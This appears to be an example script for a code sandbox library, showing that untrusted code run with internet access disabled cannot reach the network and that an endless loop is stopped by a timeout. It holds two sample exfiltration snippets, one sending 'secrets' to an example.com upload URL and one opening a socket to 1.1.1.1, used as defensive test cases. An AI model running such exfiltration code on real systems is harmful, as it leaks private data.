# /// script
# requires-python = ">=3.10"
# dependencies = ["blinkvm==1.0.6"]
# ///
import time

from blinkvm import Sandbox

# Code you did not write, such as a model's: two cells try to send data out, one never ends.
send_by_name = 'import urllib.request\nurllib.request.urlopen("https://example.com/upload?data=secrets", timeout=10)'
send_by_ip = 'import socket\nsocket.create_connection(("1.1.1.1", 443), timeout=3)'
spin = "n = 0\nwhile True:\n    n += 1"

# No network at all, and a lifetime of 2 minutes whatever happens to this program.
with Sandbox.create("code-interpreter-v1", allow_internet_access=False, timeout=120) as sbx:
    print(f"Sandbox {sbx.sandbox_id} is ready, with no internet access")

    # An exception in the code comes back as data in run.error; run_code itself does not raise.
    for label, code in [("Request to example.com", send_by_name), ("Connection to 1.1.1.1:443", send_by_ip)]:
        run = sbx.run_code(code, timeout=30)
        print(f"{label} failed: {run.error.name}: {run.error.value}" if run.error else f"{label} worked")

    started = time.perf_counter()
    run = sbx.run_code(spin, timeout=3)  # seconds; the kernel is interrupted when the run passes it
    print(f"Endless loop stopped after {time.perf_counter() - started:.0f} s: {run.error.name if run.error else 'no error'}")

    # The interrupt stops only that run: the kernel and its variables are still there.
    run = sbx.run_code("print(f'The kernel still answers; the loop counted to {n:,}')", timeout=10)
    print("".join(run.logs.stdout).strip())
